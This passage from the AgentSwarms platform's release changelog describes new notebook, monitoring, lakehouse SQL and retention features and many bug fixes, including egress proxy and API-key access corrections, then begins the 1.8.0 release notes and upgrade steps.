  under the cell's name, shown as a table, and `{{name}}` brings in a Python
  value, quoted so it cannot become SQL. From Python, `lake.sql`,
  `lake.table` and `lake.tables` read the lakehouse, `lake.write` appends,
  replaces or upserts a frame into a table, `connection(name).sql` queries a
  connection, and `.write` loads a frame into a Postgres, MySQL or SQL Server
  connection you own. All of it runs as you, with the Lakehouse editor's and
  the workbench's rules: the kernel holds no credential (a connection you own
  lends its credential for a write, as an ETL target does), and a notebook's
  queries show in Query history under Notebook. Workflow steps and published
  calls run a notebook's SQL cells and data calls the same way.

- **Notebooks: pick libraries by clicking.** A notebook's first cell is
  now its Libraries cell: chips for pandas, NumPy, Polars, DuckDB, PyArrow,
  Matplotlib, seaborn, Altair, Plotly, Streamlit, scikit-learn, SciPy,
  statsmodels, LightGBM, XGBoost, LangChain, LangGraph, LlamaIndex and the
  AgentSwarms helper, plus any other PyPI package by name and version. What
  is picked is imported when the kernel starts, before any other cell, and
  by every workflow step and published call of the notebook; a library
  turned on while the kernel runs is imported at once. New notebooks open
  with pandas, NumPy and the helper picked and an empty cell, instead of a
  page of framework examples (those are the samples). The cell commits to
  Git and exports to `.ipynb` as ordinary import code and reads back with
  its chips.

- **Monitoring opens on an Overview.** What needs attention first (a
  service down or answering badly, swarm runs and AI calls that failed in the
  last 24 hours, runs waiting for an approval), each opening its tab, then one
  tile per tab with its headline figure: services healthy, CPU and memory now,
  service log lines in the last hour, AI calls and their cost, swarm runs,
  audit events and stored data. Each figure is read the way its tab reads it;
  one that could not be read says so instead of showing 0, and "nothing needs
  attention" waits for every read it rests on. Everyone sees the tiles for what
  ran and who did what; superadmins see the machines too. It reads again every
  minute with Auto-refresh on, and asks nothing while another tab is shown.
  Each item opens its tab on the rows it counted: Traces and Swarm traces
  have a Status filter (Failed, Stopped or Succeeded; Failed, Waiting for an
  approval, Running or Succeeded), which the address sets
  (`/traces?status=error&range=1d`) and a reload keeps. Swarm traces filters
  in its query, so its count stays exact past the 200 runs it lists.
- **Usage over time** (Observability → Monitoring). CPU, memory and network of
  every container of the install, over the last 15 minutes to 7 days, for
  the platform's services or for the sandboxes people's code runs in. Each
  chart is the install's total; pick one to see every service that makes it
  up, with its own line, what it uses now and its peak. A stretch with
  nothing collected is drawn as a gap, never as zero; with no sandbox
  running, the sandbox charts read 0, and a kind that has stopped says when
  it was last seen. The history comes
  from a metrics store the Compose install now runs (VictoriaMetrics,
  Apache-2.0, service `metrics`, 15 days by default), which reads the app's
  `/api/metrics` and the new `/api/metrics/containers` every 15 seconds.
  The installers generate the token it needs; `METRICS_STORE_URL` points
  the page at your own Prometheus-compatible store instead.
  With it, the machine cards at the top of the page, which said the same
  with less, give way to one line for the replica that answered: its disk,
  its app process and the machine's load. An install without a store keeps
  the cards.
- **Service logs** (Observability → Monitoring). What every platform service
  wrote, newest first, kept for 7 days: pick a service, output or errors,
  a time range and a search, read the newest lines live, and page back
  with Older. A search finds the text as typed, part of a word
  included, in any case; it is never read as query syntax.
  The Compose install now runs a log shipper (Fluent Bit, Apache-2.0,
  service `log-shipper`, on the host's loopback only) and a log store
  (VictoriaLogs, Apache-2.0, service `logs`); each platform service logs
  through Docker's fluentd driver in its non-blocking mode, so
  `docker compose logs` still works and a service starts while the
  shipper is down. Sandboxes are not collected: their output is people's
  code and data. `LOGS_STORE_URL` points the page at your own store, and
  `LOGS_RETENTION_DAYS` sets how long the bundled one keeps lines.
  The first `docker compose up -d` after updating recreates every platform
  container once, for the logging setting; the lakehouse catalog now has
  60 seconds to stop cleanly, where a slow disk used to get the kill first
  and then spent minutes recovering on the next start.
- **SQL reference** (Lakehouse → SQL reference in the docs). Every SQL
  feature the lakehouse runs, with an example each that runs as written in
  the Query tab: joins (semi, anti, as-of, lateral), GROUP BY with HAVING,
  ROLLUP, CUBE and GROUPING SETS, ranking, LAG/LEAD, running totals and
  moving averages, QUALIFY, recursive CTEs and correlated subqueries, JSON
  paths, structs, lists, maps and VARIANT values, MERGE upserts, incremental
  loads that take late-arriving rows, deduplication, history tables (SCD
  type 2), dates, time zones, NULLs and conversions. A test runs every
  example through the Query tab's own statement guard and engine, so the
  page cannot show SQL the tab refuses.
- **Time zone for a statement** (Lakehouse → Query). A control next to
  *Run* runs the statement in a zone of your choice: `current_date`, the day
  a TIMESTAMPTZ falls on and how TIMESTAMPTZ values read follow it, and the
  result line says *times in* the zone. UTC stays the default; stored values
  never change.
- **json_each and json_tree** in the Query tab and on stored files: one row
  per key or element of a JSON value. Like `unnest`, they read nothing but
  the value they are given.
- **TIMESTAMPTZ** in the Create table dialog.
- **Remote functions** (Lakehouse). *Lakehouse → Functions → Remote*
  registers a function your statements call by name and an HTTPS endpoint
  answers: the rows it is asked about go in batches as JSON, one answer per
  row comes back, converted to the declared type. Only hosts an admin lists
  may be called; the endpoint's credential comes from a saved secret and is
  never stored or shown, even when an endpoint echoes it; answers are kept
  for the function's hours; a statement may send no more values than the
  instance allows; a write is applied once, with every answer. Callable in
  the Query tab and workflow SQL steps; Explain, views, procedures, your own
  functions, materialized views, SQL models and sandbox reads say they
  cannot, and a materialized view, procedure or function that calls one is
  refused when saved. When the endpoint refuses, the message says what to
  change: the credential, the path, the batch size or the URL.
- **Procedures** (Lakehouse). *Lakehouse → Functions → Procedures* saves
  several statements with typed `$parameters` under one name;
  `CALL name(values)` in the Query tab or a workflow SQL step runs them in
  one transaction, each with every check a Query-tab statement gets, so
  either all of them are applied or none. A value is always written in as a
  quoted value, never as SQL; a change feed read inside one moves with the
  procedure. The Query tab's result line, the Procedures tab and a workflow
  run all say what each statement did (*1. DELETE 0 · 2. INSERT 4*).
- **Your own SQL functions** (Lakehouse). *Lakehouse → Functions* saves a
  named expression over typed parameters, `net_amount(amount, tax_rate)` for
  `amount * (1 - tax_rate)`, callable in your statements in the Query tab,
  in SQL models stored as tables and in workflow SQL steps. Arguments are
  converted to their parameter types; a body reads only its parameters (no
  table, no SELECT inside it), is checked when it is saved, and can be tested
  with sample values. Changes are recorded in the audit log.
- **Workflows that start when a change feed has new rows** (Workflows).
  *Settings → Also start when a change feed has new rows* names one of your
  feeds and how often to look; each look starts a run only when changes are
  waiting, and the settings show the last look and what came of it. A SQL
  step that reads `changes(feed => …)` in a write takes the changes and
  moves the feed on.
- **SQL models that keep their table: Incremental and History, and models
  kept fresh** (SQL Models). *Incremental* writes every row once, then adds
  or updates only the rows that may be new: past the newest one already
  held (less a lookback, so late rows are taken), merged on a unique key so
  a late, older copy never wins. *History* keeps every version of each row
  with `valid_from`, `valid_to` and `is_current` (SCD type 2), closing what
  changed or left and adding new versions in one transaction. *Rebuild in
  full* starts either again, after asking. The *keep fresh* schedule checks
  every few minutes whether anything the model reads has a newer snapshot
  than its last build, and builds only then.
- **Read a table's changes in SQL, and change feeds** (Lakehouse). In the
  Query tab, `changes('sales.orders', since => 120)` returns every insert,
  delete and both sides of every update between two snapshots or points in
  time, with the same access rules as the table's *rows* link; arguments
  may also be given by name, `changes(table => …, since => …, until => …)`. A change
  feed, created on the table's page under *Change feeds*, remembers how far
  you have read: `changes(feed => 'orders_feed')` returns only what is new,
  and a write that reads it (a MERGE keeping a copy in step, an INSERT into
  an alert table) moves the feed in the same transaction as the write, so
  each change is consumed once. The page shows each feed's waiting changes,
  with *Read*, *Skip to now* and *Delete*.

- **Data retention, in one place** (observability). Admin → IAM → Settings
  has one card for how long traces and runs, audit events and the
  evidence behind answers are kept, with the defaults and ranges beside
  each field. It asks before a shorter window deletes anything, and each
  change is audited. The Audit Log page shows the rule and links there,
  instead of holding its own setting.
- **The audit chain crosses what retention removed**. Retention now
  removes audit events from the middle of the chain too (newer events
  expire while older ones are kept), so each removal writes one
  `audit.retention_purge` event into the chain, in the same transaction,
  recording the removed sequence numbers and the hash before each gap.
  *Verify integrity* crosses a gap only on that record and says how many
  it crossed; the off-box archive verifier reads it the same way. A gap
  with no record is still reported as a removed event.

- **Long statements on the Lakehouse Query tab** (R699). A statement run
  there now runs on the server, so a `CREATE TABLE … AS` or
  `INSERT … SELECT` that builds a table of billions of rows can take as
  long as it needs: the tab shows *Running* with a clock and *Cancel*, and
  picks the wait back up after switching tabs or reloading. A quick
  statement answers exactly as before. The limits are new settings under
  Admin → Developer runtime → Data platform: *Longest read* (10 minutes,
  `LAKEHOUSE_QUERY_TIMEOUT_SECONDS`) and *Longest write* (2 hours,
  `LAKEHOUSE_WRITE_TIMEOUT_SECONDS`), each at most a day. It was a fixed
  60 seconds for both, and a request held open that long is cut by a load
  balancer anyway. A write stopped by Cancel or by its limit rolls back,
  and the message now says so instead of the engine's "Interrupted!".
  One person may have three statements running at once. A reload in a
  statement's first seconds, or a dropped connection as you press *Run*,
  no longer loses it: the page asks the server about the statement by its
  id, and says so when the server never got it.

- **Upload files of up to 1 GB into the lakehouse** (R690). Sheets (a
  table sheet's *Upload file*, and *Import* for any file too large for
  grid sheets), the Lakehouse page (*New table* → *Upload a file*) and
  the Data Catalog (*Upload data* → *Store as: Lakehouse table*) all send
  a CSV, TSV, Excel, Parquet or JSON file straight into a new lakehouse
  table, with no limit on its rows. The file streams to the server's disk
  instead of passing through the page, so the browser never holds it;
  the engine reads every row to type each column. Measured on the test
  install: a 712 MB CSV of 10 million rows sent in about 20 s and loaded
  in about a minute and a half, a full Excel sheet of 1,048,575 rows
  loaded in about 12 s. Excel brings one sheet,
  chosen in the dialog from the file's own index. The limit is
  `LAKEHOUSE_UPLOAD_MAX_MB` (1024; it was a 50 MB CSV limit,
  `SHEETS_UPLOAD_MAX_MB`, which is still read), and Node now waits an
  hour, not five minutes, for a request body (`HTTP_REQUEST_TIMEOUT_MS`).
- **Table sheets of any size** (R692). A table sheet of millions or
  billions of rows scrolls to its last row: past about a million rows the
  scrollbar stands for the whole table, while the wheel still moves row
  by row, and *Ctrl+↓* / *Ctrl+End*, *Ctrl+↑* and *Page Down* move as in
  Excel. A sheet with no sort and no calculated column reads each page in
  the table's own order, which skips straight to it: on 10 million rows
  the engine read a page in 0.06 s, against 3.4 s for the first page and
  6.7 s for the last before, and the total is counted once instead of on
  every row.

### Fixed

- **The upgrade check no longer calls a wider table result a break.** A
  function returning `TABLE(...)` that keeps its columns, in order, and adds
  more after them still serves the previous release, which reads its columns
  by name; the check called it a changed result. Found on
  `audit_chain_verify()`, which now also says how many gaps retention left.

- **A deactivated user's API keys stop working, as the docs said.** The AI
  Gateway, ML model, notebook, swarm and published MCP server keys were
  checked for being active and in date, never for whether their owner was
  still allowed in, so a banned user's keys kept working. Each now asks
  about the owner (the same rule as signing in) and refuses with a sentence
  saying why; a key is refused, not revoked, so it works again when its
  owner is reactivated.

- **The SQL workbench says what Upload data takes.** The line under the
  button read "In-memory tables · read-only SELECT · capped at 50 rows",
  from before uploads could go into the lakehouse. It now gives the
  server's own limit, "up to 1 GB as a lakehouse table" unless
  configured otherwise, or the dataset limit where there is no lakehouse.
  The 50 rows were only ever how many rows a browser query shows on
  screen; the results still say so when they cut, and Export writes them all.

- **AWS: the lakehouse catalog is created on the VM and ECS targets.** The
  app is configured to use a `lakehouse_catalog` database and role on RDS,
  but only the EKS deploy Job created them: the VM and ECS deploy task never
  gave the bootstrap step the catalog's password, so it skipped them, and
  the lakehouse had no catalog. It does now.

- **AWS ECS: the egress proxy can fetch its allow-list.** It pulls the list
  from the app on port 8080, which its security group did not allow (only
  80, 443 and the object-store ports), so it never had one and every
  sandbox's outbound request was refused. It may now reach the app, the
  same way the sandboxes call back to it.

- **AWS: Supabase's services survive a lost copy, node or zone.** Sign-in,
  the REST API and uploads go through Supabase's gateway, whose load-balancer
  health check answered "ok" whatever was behind it: a VM, task or pod whose
  GoTrue or PostgREST had died kept getting its share of requests, which
  failed. The check now passes only when GoTrue, PostgREST (whose admin
  server is turned on for it) and storage-api each answer their own liveness
  check, none of which needs the database, so an RDS failover still does not
  empty the pool. On ECS the Supabase service now spreads its tasks over the
  zones, as the app's services did; on EKS its pods spread over zones and
  nodes, and every one has readiness and liveness probes (PostgREST had none).
  The gateway also gets the disruption budget GoTrue, PostgREST and
  storage-api already had, so a node drain can no longer evict every gateway
  at once and take sign-in with them. Checked with the chart rendered for EKS
  (`helm lint --strict`, `helm template`), `nginx -t` on the gateway
  configuration as EKS, the VMs and ECS each fill it, and the health check run
  live against stand-in services, each failing in turn.

- **Agent Chat's memory chip shows what the agent recalled.** The chat
  route says what long-term memory recalled for a turn as `recalled` and
  `summaryUsed`; the page read `items` and `summary_used`, so the "Memory: N
  items recalled" chip under an answer never appeared. The page now reads
  the route's names, the chip's toggle says whether it is open, and the
  Agent Chat guide says the chip is on the latest reply only.

- **A photo refused the whole Agent Chat turn.** An attached image was sent
  as the file was, again with every later turn, and counted against the
  chat's 500k-character text ceiling: any photo over about 375 KB was refused
  with "Start a new chat, or trim the history", which did not help. Images
  are now made smaller in the browser before they are attached (longer edge
  1,568 pixels, as a JPEG) unless they are small already, and count against
  a ceiling of their own: up to about 730 KB each, and 20 images and 4.3 MB
  in a chat. One that would not fit is refused when it is attached, naming
  the file. The Image Playground, which promised 8 MB inputs and failed the
  run past the same 375 KB, sends its inputs by the same rules, and
  **Edit this** no longer says it added a fifth input when four were there.
- **Full data could give a Visual BI chart fewer rows than Sample.** Sample
  is the dashboards' snapshot cap (`PUBLIC_BI_SNAPSHOT_ROWS_CAP`, up to
  100,000) and Full was a fixed 50,000, so an install that raised the cap
  past 50,000 got less for asking for all of it. Full is now 50,000 or the
  cap, whichever is higher.
- **Agent Chat's models never saw an attached image.** The chat route
  flattened every chat model's messages to text, so a photo reached the
  model as sixty characters of its base64, not as a picture; only image
  models were ever sent one. An image is now sent to a model that reads
  images (OpenRouter's model list says which; for other providers the
  model's name does), through OpenAI-compatible providers as it is and to
  Anthropic and Gemini in their own formats. A model that does not, or one
  the app cannot tell about, is told an image was there and why it was not
  sent, and the chat shows the reason. Each image is named for the model.
  A document-reading run on Gemini's own API, which failed as soon as it
  sent page images (the adapter read every message as text), now sends them
  as images.
- **A long attached document was cut without a word.** Only its first
  12,000 characters reach the model, as before, but its chip now says how
  much of it is sent, and the model is told the rest was not.
- **A listed LAN address was reachable on every port.** Under the egress
  proxy's Compose rules, an address on the allow-list inside an allowed
  private range (a LAN object store on 192.168.1.85, say) answered on any
  port, SSH included. It is now reachable on 80, 443, 9000 and 19000 only.
  (Found while testing the new proxy, before release.)

- **The egress proxy on Kubernetes could not start under `runAsNonRoot`.**
  The chart set it while the image named its user (`USER squid`), and
  Kubernetes refuses a user it cannot read as a number. The proxy and the
  object store now run as numeric users (10002 and 1000).

- **On AWS, sandboxes could not reach the lake bucket through the proxy.**
  The app added `LAKEHOUSE_S3_ENDPOINT` to the allow-list, which ECS and EKS
  leave empty, so the bucket's host (`<bucket>.s3.<region>.amazonaws.com`)
  was on no list. The app now adds the bucket's own host, and with no
  endpoint set, AWS S3 in the lake's region.

- **Monitoring showed the egress proxy as degraded while it worked.** It
  checks that port 3128 accepts a connection; an HTTP request that is not
  proxied gets a 500 from the new proxy.

- **A pipeline's Runs tab showed a failed run's traceback, not its cause.**
  It printed the traceback's last line (a bare `URLError` for a refused host)
  while the Runs page explained the same run. The tab now shows the same
  explanation, with the raw line on hover. A refusal printed as `407 Proxy
  Authentication Required` is now explained as the proxy's refusal, too.

- **A package installed in a notebook could not be imported until a
  restart.** `!pip install x` then `import x` failed with
  `ModuleNotFoundError` in the same kernel: pip installs under `~/.local`,
  which starts empty, and Python looks for that directory only when it
  starts. The kernel image now creates it first, so the package imports in
  the same cell. An MCP server's declared packages that the image does not
  ship failed the same way, and now import. Takes effect with the new
  notebook runtime image.

- **The LLM gateway tab sent people to a setting by the wrong name.** It
  said agents opt in with "Route through gateway" in their tool settings;
  the switch is **Route through LLM gateway**, on an agent's Model tab. The
  tab, the Integrations docs and the note shown when an agent becomes a
  swarm node now name it so. The docs also gained the gateway's fields one
  by one and what each answer of its check means.

- **A workflow SQL step that wrote recorded one row.** A write answers one
  row holding its count, and the step recorded the length of that answer, so
  every INSERT or CREATE TABLE … AS showed `row_count=1`. A write now records
  the rows it wrote (`rows_written`); a read still records `row_count`.

- **A workflow SQL step stopped at 60 seconds.** It ran with the time limit a
  dashboard waits, so a scheduled MERGE or CREATE TABLE … AS over a large
  table was cut off. It now has the Query tab's limits (*Longest read* and
  *Longest write*, under Admin → Developer runtime → Data platform).

- **The Workbench refused ordinary reads.** Its read-only check matched
  keywords anywhere in the text, so `replace(name, 'a', 'b')`, `SELECT *
  REPLACE (…)` and a column named `merge` were refused as writes, in the
  Data Catalog workbench and on every warehouse connection. `replace(` is
  now read as the function it is (`REPLACE INTO` and every data-modifying
  CTE are still refused), and a refusal of a keyword says to put a column
  of that name in double quotes, on the in-browser engine too, which had
  answered every refusal with one fixed sentence. FROM-first queries
  (`FROM orders SELECT region`) run on local tables and stored files.

- **Retention settings that disagreed** (observability). The Audit Log
  page assumed 14 days when it could not read the setting while the purge
  assumed 365; trace retention allowed 0 to 3,650 days in IAM while audit
  allowed 1 to 365 on its own page, and the audit setting saved without an
  audit event. One default, one range and one audited writer now.
- **Unbounded deletes in retention**. The audit purge and the expiry of
  decisions each ran as one DELETE over everything past the window; both
  now go in batches, like the trace purge.

- **A statement you stopped is no longer called an error** (R701). A
  Lakehouse Query tab statement cancelled, or stopped at its time limit,
  was filed as an error: the History tab badged it in red and the Query
  history page counted it under *Failed*. History now marks it
  *cancelled* or *stopped*, with its message on hover; Query history shows
  the message in grey and leaves it out of *Failed*. A cancelled Spark
  statement is recorded as cancelled too.

- **A write that calls AI functions is applied once** (R700). A
  statement with `ai_*` calls runs in passes, the first answering each
  call it has no answer for with NULL; each pass committed on its own, so
  `CREATE TABLE … AS SELECT …, ai_classify(…)` (the AI SQL guide's own
  example) left a table of NULLs behind and then failed on "already
  exists", and `INSERT … SELECT` inserted every row twice, once with
  NULLs. A write now runs each pass in a transaction and keeps only the
  answered one. Cancel and the time limit, which interrupted nothing while
  the model was being asked, now stop the model calls and the next pass.

- **The first lakehouse page after a restart no longer waits for the
  engine to start** (R698). Each server worker now starts its lakehouse
  engine in the background as it starts, instead of on its first
  lakehouse request. Readiness does not wait for it, and while the
  catalog is still starting up the worker keeps trying for up to ten
  minutes before leaving it to the first request, as before. Measured
  on the test install: the engine's start (2.2–2.8 s per worker) is done
  before the first page opens, and the explorer's first load after a
  restart went from 2.3–4.8 s to 2.2–2.3 s (1.2 s once warm; the rest is
  each table's file metadata, read once per engine). An engine uses about
  125 MB per worker, now from boot. Nothing starts when the lakehouse is
  not configured.

- **A CSV in Windows-1252 keeps its é, £ and €** (R690). Every CSV path
  read files as UTF-8 only, and Excel on Windows saves *CSV* in
  Windows-1252: the browser replaced each such byte with U+FFFD, so
  *Café* arrived as *Caf?*. Sheets' import, the Data Catalog's upload and
  every lakehouse upload now read a byte-order mark, UTF-8, or
  Windows-1252 by that rule, and say which they used.
- **A character split across two network chunks is kept** (R690). The
  dataset upload handed each chunk to its CSV parser as bytes, and the
  parser turned each into text on its own, so an *ü* or *€* whose bytes
  straddled two chunks became two replacement characters; how many
  depended on where the network split the upload.
- **No DuckDB extension loads itself into the lakehouse engine** (R690).
  The guard on write statements refuses the file-reading functions of the
  extensions the engine has loaded, and automatic loading was on, so an
  extension installed but not loaded would have slipped past it. The
  engine now loads everything it uses at start (Excel included) and turns
  automatic install and load off.
- **A download or a prep flow that was cut says so** (R693). The engine
  hands the app at most 100,000 rows of one read; a Sheets download and a
  data prep flow over a lakehouse table asked for one row more than their
  own limit to see a cut, never saw it at that cap, and said nothing was
  left out. Both now read the engine's own flag, and the download names
  which limit stopped it.
- **An uploaded file keeps its row order** (R694). The lakehouse writer
  stores rows as each reading thread hands them over, so a file of more
  than about 120,000 rows landed in blocks out of order: a 10-million-row
  CSV opened in Sheets at order 332,298, and an ORDER BY did not change
  it. A CSV or TSV is now read on one thread, which in the engine alone is
  also twice as fast (10 million rows in 43 s against 93 s; the whole load
  on the test install went from about 100 s to 85 s), and a Parquet or
  JSON-lines file is gathered before it is written; Excel and JSON arrays
  already kept their order.
- **The Data Catalog shows an uploaded lakehouse table at once** (R695).
  *Upload data* said the new table was in the catalog, but the Catalog
  pane, kept open behind the Workbench, re-read only local datasets when
  it came back into view, so the table appeared only after a reload.
- **£, € and ¥ amounts keep their sign in a grid sheet** (R696). The
  engine read *£12.50* as the number 12.5 but gave only *$* amounts a
  currency format, so a typed or imported *£12.50* showed as *12.5*.

- **Six more lists can be typed** (R689). The same field as R687 was in a
  swarm component's select options, a swarm form field's options, the
  agent node's *Allowed workflow IDs* for the n8n tool, a data pipeline
  rule's allowed values, a SQL model's *Accepted values* test and a
  sheet's conditional-format *Applies to*: a comma typed at the end
  vanished, so the next value ran into the last. They all keep what you
  type now, and a test fails on any new field built the old way.
- **An ontology action type is checked before it is saved** (R688). In
  **New action type**, switching *Does* from *Create an object* to
  *Change an object* kept the key among *Sets these properties*, its chip
  on and disabled, so it could not be turned off, and the saved model then
  listed *changing it is not a modify*. A duplicate name, or a create
  without its key, saved the same way. Changing *Does* now drops what the
  new kind cannot set (a create's key becomes required), each field says
  what is wrong under it, and **Save** stays off until nothing is. The
  *Does* menu reads *Change an object*, as the field does, not *Change An
  Object*.
- **Lists in the ontology editor can be typed** (R687). A type's *Also
  called*, a value type's *Allowed values* and an *Allowed values* rule
  rebuilt their text from the saved list on every keystroke, so a comma
  or a new line typed at the end disappeared before the next value, and
  so did a space at the end of a word: *credit note* came out as
  *creditnote*. The fields now keep what you type and save the list it
  says.
- **Adding a document no longer adds it twice** (R686). In a knowledge
  base's **Add documents** dialog the button came back as soon as the
  document was saved, while it was still being indexed (about 15 seconds
  for a short one), and still read *Add 1 document & process*. A second
  click added the same document again, and both copies were indexed. The
  button now stays off until indexing ends and says which step it is on:
  *Adding…*, then *Indexing…*.
- **The ontology editor checks what its save checks, and a refused save
  says which field** (R685). A link's *Name, read from the To side* and an
  interface's property names were saved as typed, while the save takes
  only snake_case: typing `Customer orders` failed every autosave with
  `Not saved: linkTypes.0.inverseName — snake_case, starting with a
  lowercase letter`. Both are now checked when you leave the field, like
  the other names, and the message offers a name that fits. Text fields
  stop at the lengths the model keeps (a label 120 characters, a
  description 4,000), a key at eight properties. A draft that still
  breaks a rule, such as an expression emptied to be retyped, is checked
  in the browser and named in words (*Not saved. The metric
  Customer.customer_count: Expression is empty*) in one toast, not one
  per pause. The same words reach the Problems list, a copy, a proposal
  and an import. Clicking **Not saved** tries the save again: it used to
  reload the model and drop every unsaved edit. A new rule of any kind but
  *Condition must hold* was saved with the empty condition the dialog
  opens with, and from then on the model would not save at all; a rule now
  keeps only the fields its kind reads.
- **A knowledge base keeps its chunk settings, and every document follows
  them** (R684). The Chunking tab's values were never saved: they went
  back to their defaults on every reload and reached only documents pasted
  or uploaded in that visit. A document from a URL, GitHub or a scheduled
  sync was cut flat at 256 tokens whatever the tab showed, while the tab
  said its settings applied to "documents added from now on". They are now
  saved with the knowledge base (**Save chunking settings**) and cut every
  document added to it, however it arrives. The default is one value
  everywhere: 256 tokens with 40 overlap, paragraph-based, where the tab
  used to open on 512 and 50. Chunk size takes 64 to 2048 tokens and
  overlap up to half of it (the tab offered 8192 and 1024, which the
  splitter cut down without saying). The strategy list keeps the three
  that behave differently: Recursive character and Semantic chunking ran
  the paragraph splitter, and a knowledge base saved with either opens on
  Paragraph-based.
- **The Lakehouse table list follows what the editor changes** (R683). A
  CREATE, ALTER or DROP run in the query editor left the list as it was,
  so a table renamed there kept its old name in the list until Refresh.
  The list now reloads after any statement that isn't only a read. The
  card for a table that can't be opened now states the whole name rule:
  it told a name like `2024_sales`, whose only fault is the leading digit,
  that it was "outside lower-case letters, digits and _".
- **Every page that names a lakehouse table takes the Lakehouse's
  rule** (R682). Sheets' import and Save to lakehouse, Iceberg publish,
  inspect, maintenance and time travel, a feature view's training set
  and an ML experiment's source refused a table starting with `_` that
  the Lakehouse opens, and an Iceberg mount skipped such catalog tables.
  The Iceberg import went the other way, naming its new lakehouse table
  with the catalog's rule (capitals, hyphens, 128 characters), which made
  a table no page could open; it now takes the lakehouse's. Each refusal
  names its field and says the rule in words.
- **An agent's web tools say where their key comes from** (R681). The
  Tools tab told people to connect Firecrawl "in Connectors", and a
  swarm agent node said it used "the workspace Firecrawl key from
  Connectors"; there is no such page. Both now say what a run uses: the
  Firecrawl key the server is set up with, or else the one the person
  running the agent saved under **Integrations → Web search**, and with
  neither, DuckDuckGo's instant answers for search and the built-in
  reader for pages. A provider that takes a key, picked with none, now
  says it runs as built-in Firecrawl until one is picked, which is what
  it did. The option reads **Built-in Firecrawl** in both places.
- **The Lakehouse opens every table the app makes, and a refused name
  says the rule in words** (R680). SQL models and feature views are
  named starting with a letter or `_` (a `_stg_orders` staging model is
  the usual case), and ML batch scoring wrote to such names too, but
  the Lakehouse pages took a table's name only with a letter first, so
  those tables were listed and could not be opened. Table names now
  take a leading `_`. Data prep and scheduled or API batch scoring took
  output names up to 128 characters, which no page could open; they are
  held to 63. A schema or table name the server refuses now reads
  _Table name: lower-case letters, digits and \_, not starting with a
  digit, up to 63 characters_ rather than a regular expression, in New
  schema, New table, Mount data lake, Save as view and the ML dialogs,
  and **Save as view** says it as you type, with a name that fits.
- **A new table gets a name every page can open** (R679). The engine
  keeps a table's name as written, so `CREATE TABLE sales.Orders` made a
  table named `Orders`, which the Object explorer listed and queries
  could read, but whose tab stayed on its loading placeholder for good:
  every table page takes only lower-case names. The editor now refuses
  such a name for a table, a view or a rename, and says the name that
  fits (`Write sales.orders`). A table already named that way opens to a
  card that says why and puts the rename in the editor; any other table
  that fails to open says what failed, with **Try again**.
- **A table can be partitioned or clustered by a column named with
  capitals** (R678). The Partition and Layout dialogs list every
  column, but Apply partitioning and Rewrite now refused a key such as
  `CustomerID` with the pattern for names this app creates, and the
  partition count beside the picker never appeared for it. A key is now
  any column the table has; each is still checked against the table and
  quoted before any SQL is built. The Lakehouse querying guide gained
  the fields of both dialogs.
- **A column named with capitals can be hidden** (R677). A table's
  Security dialog lists every column under "Columns they can't read",
  but Apply security accepted only lower-case names, so a column such as
  `CustomerID` or `Email`, which a pipeline or a quoted `CREATE TABLE`
  keeps as written, was refused and stayed readable to everyone the
  schema is shared with. A hidden column is now any column the table
  has, checked against the table when the rule is saved; a name it lacks
  is refused by name. A rule naming a tag that is not allowed says what
  a tag may hold. The Lakehouse security guide gained the steps and
  every field of a table's security and of a tag rule.
- **A field the server refuses is said in words, in every dialog**
  (R676). A refused field came back as the validator's raw output, for
  example Lakehouse → Shares with a "Shared as" name holding a space:
  `[ { "origin": "string", "code": "invalid_format", … } ]`. Every
  server-function call now turns that into the check's sentence. The
  Shares fields name themselves and what they take (Shared as: letters,
  digits, `_` and `-`, up to 128; Expires in days: 1 to 3,650), and
  their boxes stop at the lengths the server allows. The Lakehouse
  sharing guide gained the steps and every field of a share, its tables
  and its recipient tokens, including what `@me` means in a share's row
  filter.
- **A published notebook says when its key calls a function it does not
  define** (R675). The notebook ran and the call answered 200 with an
  empty `result`, the same as a function that returned nothing. The
  Publish dialog fills in `entrypoint`, so a notebook published without
  defining that function answered every call this way. Such a call is
  now refused with `422 entrypoint_missing`, before a sandbox starts.
  The dialog warns as the name is typed. The publishing guide also no
  longer says an empty entrypoint returns the last expression: the
  notebook runs, and the result is empty.

## 1.8.0 — 2026-12-09

AgentSwarms 1.8.0 makes the platform easier to find your way around, and fills out machine
learning and BI. The menu is grouped by job, search finds your own work, and new pages
gather what you made (My work), everything that ran (Runs), every query and what it cost
(Query history), and what you deleted (Trash, with restore). An assistant sits beside every
page; it answers about one of your things and asks before it runs one. The handbook is
rewritten as task pages with screenshots, tutorials done in the app, and a reference for
every setting. Machine learning gains MLflow tracking, export and import, warm endpoints on
KServe, pipelines on Kubeflow from your own repository, GPU training, drift on live traffic
over time, forecasts with known-ahead drivers, and models proposed in chat and trained on
your yes. BI gains reports with parameters, sent on a schedule; dashboards that refresh
every few minutes; more visuals the AI can choose; charts that combine each measure its own
way; and dashboards, reports and analyst answers that read the lake at one moment. Personal
data is found from what a column holds, and kept out of the catalog, shares and quality
findings. On AWS, a one-machine size and a smaller highly available one. Agents start n8n workflows through their webhook, and every answer read from a server you named has a size limit. Read Upgrading
before you move: 32 migrations to apply in order, and a few changes in behaviour.

### Upgrading

- **An AWS install at `size=dev` changes on its next apply** (R622). `dev`
  now runs a NAT instance instead of a NAT gateway, a `db.t4g.micro` database,
  one ECS host or VM of `t4g.large` (EKS: one `t4g.xlarge` node), and a sandbox
  pool that starts from none. The apply replaces the NAT and the hosts, and
  modifies the database in place, which restarts it. To stay closer to the
  old shape, pass `nat = "gateway"`, `db_instance_class = "db.t4g.medium"` and
  `instance_type = "t4g.xlarge"`. Other sizes are unchanged.

- **An agent whose SQL query tool is narrowed to tables no longer reaches
  warehouses** (R613). Until now the warehouse tools came with SQL query
  whatever tables were picked. After upgrading, an agent or swarm node with
  tables ticked queries only those tables; to let it reach a warehouse or the
  lakehouse as well, tick the connection under **Allowed connections**, below
  the tables. Agents with nothing ticked keep every table and connection, as
  before. No migration.

- **Apply migration `20261217000000`** (R653) so `SPARK_PROVIDER` in the
  server's environment decides where Spark runs until Admin → Developer
  runtime saves a choice. It clears the saved provider only where it was
  still the `static` default with no Spark Connect URL beside it; a saved
  Kubernetes choice or endpoint is kept. Until it is applied, the provider
  stays `static` whatever the variable says, as before, and nothing else
  changes. The previous release reads a cleared value the same way: the
  variable, then `static`.

- **Apply migration `20261216000000`** (R576) so a dashboard can refresh
  every 5, 15 or 30 minutes. It widens what the schedule's cadence accepts;
  every existing schedule keeps its value. Until it is applied, choosing a
  minute cadence in Schedule & alerts is refused with the database's message,
  and hourly, daily and weekly work as before. The previous release reads a
